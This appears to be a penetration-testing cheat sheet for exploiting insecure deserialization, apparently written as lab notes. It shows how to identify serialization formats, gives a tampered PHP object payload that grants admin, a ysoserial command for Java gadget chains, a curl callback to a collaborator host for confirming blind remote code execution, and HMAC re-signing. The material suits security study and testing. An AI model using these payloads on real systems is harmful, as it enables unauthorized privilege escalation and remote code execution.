# Insecure Deserialization

Find a serialized object the app accepts (cookie, hidden field, body), tamper, resend.
Use **Inspector/Decoder** to base64-decode, edit, re-encode.

## Probe — identify the format
```
O:4:"User":2:{...}        → PHP
rO0AB.. / aced0005        → Java
{"@type":"..."}           → JSON (Jackson/fastjson)
!!python/object           → pickle / YAML
```

Branch:
```
readable object   → (1) edit attributes
magic method sink → (2) gadget chain
signed object     → (3) re-sign
```

## (1) Edit attributes (PHP)
Flip a field; **fix length prefixes** (`s:5:"admin"` must match the new length):
```
O:4:"User":2:{s:8:"username";s:6:"carlos";s:7:"isadmin";b:1;}
```

## (2) Gadget chains
- **Java** — ysoserial:
  ```
  java -jar ysoserial.jar CommonsCollections4 'COMMAND' | base64
  ```
  Try the gadget matching the classpath (`CommonsCollections1..7`, `Groovy1`).
- **PHP** — craft the object using leaked source; `__destruct`/`__wakeup` is the sink.
- **Scan** — Burp **Deserialization Scanner** extension.

Confirm blind RCE via **Collaborator** (`curl BURP-COLLAB`) or a sleep delay.

## (3) Signed objects
Recover the HMAC key (brute-force / leaked / default), re-sign the tampered object, resend.
